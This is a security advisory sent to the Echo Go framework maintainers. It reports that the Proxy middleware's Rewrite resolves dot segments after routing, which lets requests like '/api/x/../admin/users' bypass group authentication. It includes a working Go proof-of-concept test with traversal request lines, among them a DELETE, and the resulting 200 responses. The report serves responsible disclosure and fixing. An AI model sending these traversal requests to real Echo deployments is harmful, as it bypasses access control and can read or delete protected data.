> Original report text sent to the maintainers (Nov 2026). The severity shown here is the severity I suggested; the severity on the published GitHub advisory was set by the maintainers (see the README table).

# Proxy middleware Rewrite resolves dot segments after routing, bypassing route- and group-level access control

**Packages:** `github.com/labstack/echo/v5` <= 5.4.6, `github.com/labstack/echo/v4` <= 4.16.5 (Go)
**CWE:** CWE-22 (Path Traversal) / CWE-863 (Incorrect Authorization)
**Suggested severity:** Critical. CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` (9.1), the same class of impact as GHSA-cxf3-9h37-7rr8.

## Impact

When the Proxy middleware uses `Rewrite` or `RegexRewrite`, Echo resolves `.` and `..` segments in the rewritten path. It does this after the router has already chosen the route, and therefore after it has decided which group or route middleware runs.

A request such as `/api/x/../admin/users` matches the `/api/*` proxy route, not a protected `/api/admin/*` group. After the rewrite, the upstream receives `/admin/users`. Any authentication or authorization that the application enforces with Echo middleware on `/api/admin` is skipped, for every HTTP method.

No credentials or special configuration are needed beyond a proxy route with `Rewrite`. That is the documented use, for example `Rewrite: {"/api/*": "/$1"}` or `"/js/*": "/public/javascripts/$1"`.

## Details

- `rewriteURL` builds the new target with `req.URL.Parse(replacer.Replace(v))`, which calls `url.ResolveReference` and so removes dot segments:
  - v5: https://github.com/labstack/echo/blob/f275a6b/middleware/middleware.go#L74
  - v4: https://github.com/labstack/echo/blob/1a99655/middleware/middleware.go#L75
- The Proxy middleware calls it after routing:
  - v5: https://github.com/labstack/echo/blob/f275a6b/middleware/proxy.go#L287
  - v4: https://github.com/labstack/echo/blob/1a99655/middleware/proxy.go#L286
- The router matches the raw path, which still contains `..`. Without `Rewrite`, the upstream receives that raw path unchanged, so it is the rewrite step that turns the alias into the protected path.
- The static handlers already reject dot segments (`hasUncleanPath`, fixed under GHSA-3pmx-cf9f-34xr). The proxy rewrite path has no equivalent check.
- `middleware.Rewrite` used with `e.Pre` is not affected, because it rewrites before routing.

## Proof of concept

Save as `zz_poc_b1_tcp_test.go` in the v5 repository root and run `go test -run TestPoC_B1_OverTCP -v .`:

```go
package echo_test

import (
	"bufio"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/labstack/echo/v5"
	"github.com/labstack/echo/v5/middleware"
)

// requireAuth (from the shared test helper): only "Authorization: Bearer admin" passes.
func requireAuth(next echo.HandlerFunc) echo.HandlerFunc {
	return func(c *echo.Context) error {
		if c.Request().Header.Get("Authorization") != "Bearer admin" {
			return c.String(http.StatusUnauthorized, "auth required")
		}
		return next(c)
	}
}

// B1 over a real listener: the raw request line keeps "..", as `curl --path-as-is` sends it.
func TestPoC_B1_OverTCP(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, "upstream saw "+r.Method+" "+r.URL.Path)
	}))
	defer upstream.Close()
	u, _ := url.Parse(upstream.URL)
	e := echo.New()
	e.Group("/api/admin", requireAuth)
	e.Group("/api", middleware.ProxyWithConfig(middleware.ProxyConfig{
		Balancer: middleware.NewRoundRobinBalancer([]*middleware.ProxyTarget{{URL: u}}),
		Rewrite:  map[string]string{"/api/*": "/$1"},
	}))
	srv := httptest.NewServer(e)
	defer srv.Close()
	for _, line := range []string{"GET /api/admin/users", "GET /api/x/../admin/users", "DELETE /api/x/../admin/users/1"} {
		conn, _ := net.Dial("tcp", srv.Listener.Addr().String())
		fmt.Fprintf(conn, "%s HTTP/1.1\r\nHost: gw.example\r\nConnection: close\r\n\r\n", line)
		resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
		if err != nil {
			t.Fatal(err)
		}
		b, _ := io.ReadAll(resp.Body)
		conn.Close()
		t.Logf("%-34s -> %d %q", line, resp.StatusCode, strings.TrimSpace(string(b)))
	}
}
```

The key setup is:

```go
e.Group("/api/admin", requireAuth) // gateway auth for the admin API
e.Group("/api", middleware.ProxyWithConfig(middleware.ProxyConfig{
	Balancer: middleware.NewRoundRobinBalancer([]*middleware.ProxyTarget{{URL: upstreamURL}}),
	Rewrite:  map[string]string{"/api/*": "/$1"},
}))
```

Sent over a real listener (equivalent to `curl --path-as-is`), v5.4.6 returns:

```
GET /api/admin/users               -> 401 "auth required"
GET /api/x/../admin/users          -> 200 "upstream saw GET /admin/users"
DELETE /api/x/../admin/users/1     -> 200 "upstream saw DELETE /admin/users/1"
```

v4.16.5 gives the same result with the v4 version of the test (`zz_poc_test_v4.go`, test `TestPoC_B1_ProxyRewriteDotSegments`).

Note on deployments: front proxies that pass the request line through unchanged, such as nginx `proxy_pass` without a URI part, keep the `..`. Echo exposed directly does too.

## Suggested fix

Reject requests whose `URL.Path` or `URL.RawPath` contains dot segments before applying proxy rewrites, reusing `hasDotOrEmptySegment`. Alternatively, after rewriting, verify that the resolved path still starts with the rewrite target's literal prefix.

## AI disclosure

AI tools were used to help find this and to draft this report. I reproduced every result above myself with the attached tests.
